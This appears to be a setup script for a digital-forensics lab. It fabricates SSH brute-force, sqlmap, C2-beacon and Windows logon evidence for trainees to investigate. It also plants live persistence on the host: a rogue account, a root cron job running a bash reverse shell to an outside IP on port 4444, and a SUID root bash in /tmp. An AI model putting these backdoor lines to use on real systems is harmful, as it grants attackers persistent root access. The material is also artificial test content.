#!/bin/bash
export DEBIAN_FRONTEND=noninteractive
apt-get update -y >/dev/null 2>&1 || true
apt-get install -y jq tcpdump tshark python3-scapy >/dev/null 2>&1 || true
mkdir -p /root /var/log/nginx

# --- SSH brute force + success + persistence creation (auth.log) ---
AL=/var/log/auth.log; : > "$AL"
for i in $(seq 1 23); do echo "Nov 25 01:$(printf %02d $((10+i%40))):$(printf %02d $(((i*7)%60))) web01 sshd[$((2200+i))]: Failed password for root from 203.0.113.50 port $((40000+i*13)) ssh2" >> "$AL"; done
for i in $(seq 1 6); do echo "Nov 25 01:$(printf %02d $((20+i))):$(printf %02d $(((i*11)%60))) web01 sshd[$((2300+i))]: Failed password for admin from 198.51.100.7 port $((41000+i*7)) ssh2" >> "$AL"; done
echo "Nov 25 02:01:44 web01 sshd[2299]: Accepted password for root from 203.0.113.50 port 51515 ssh2" >> "$AL"
echo "Nov 25 02:03:10 web01 sudo:   root : TTY=pts/1 ; PWD=/root ; USER=root ; COMMAND=/usr/sbin/useradd support2" >> "$AL"

# --- Earlier web recon from the same attacker (nginx access.log) ---
cat > /var/log/nginx/access.log <<'LOG'
203.0.113.50 - - [25/Nov/2026:00:40:11 +0000] "GET /products?id=1 HTTP/1.1" 200 800 "-" "sqlmap/1.7"
203.0.113.50 - - [25/Nov/2026:00:40:12 +0000] "GET /products?id=1-UNION-SELECT-NULL HTTP/1.1" 500 0 "-" "sqlmap/1.7"
203.0.113.50 - - [25/Nov/2026:00:40:13 +0000] "GET /products?id=1-OR-1=1 HTTP/1.1" 500 0 "-" "sqlmap/1.7"
10.0.0.5 - - [25/Nov/2026:08:00:01 +0000] "GET / HTTP/1.1" 200 1024 "-" "Mozilla/5.0"
LOG

# --- Host persistence: rogue account + cron reverse shell to C2 ---
useradd -u 1337 -M -s /bin/bash support2 2>/dev/null || true
cat > /etc/cron.d/apache-maint <<'CRON'
* * * * * root bash -i >& /dev/tcp/45.133.1.77/4444 0>&1
CRON
# SUID root backdoor dropped in /tmp
cp /bin/bash /tmp/rootbash 2>/dev/null
chmod 4755 /tmp/rootbash

# --- Network capture: implant beacons to the C2 domain/IP ---
python3 - <<'PY' 2>/dev/null || true
from scapy.all import Ether, IP, TCP, UDP, DNS, DNSQR, Raw, wrpcap
pkts = [
  Ether()/IP(src="10.0.0.9", dst="8.8.8.8")/UDP(sport=50000, dport=53)/DNS(rd=1, qd=DNSQR(qname="evil-c2.ru")),
  Ether()/IP(src="10.0.0.9", dst="45.133.1.77")/TCP(sport=40002, dport=80)/Raw(load="GET /gate.php HTTP/1.1\r\nHost: evil-c2.ru\r\nUser-Agent: implant\r\n\r\n"),
]
wrpcap("/root/capture.pcap", pkts)
PY

# --- Windows SIEM: attacker pivoted to a Windows server over RDP ---
: > /root/winsec.json
for i in $(seq 1 15); do echo "{\"EventID\":4625,\"TargetUserName\":\"Administrator\",\"IpAddress\":\"203.0.113.50\"}" >> /root/winsec.json; done
echo '{"EventID":4624,"TargetUserName":"Administrator","IpAddress":"203.0.113.50","LogonType":10}' >> /root/winsec.json
echo '{"EventID":4720,"TargetUserName":"svc_backup2","SubjectUserName":"Administrator"}' >> /root/winsec.json
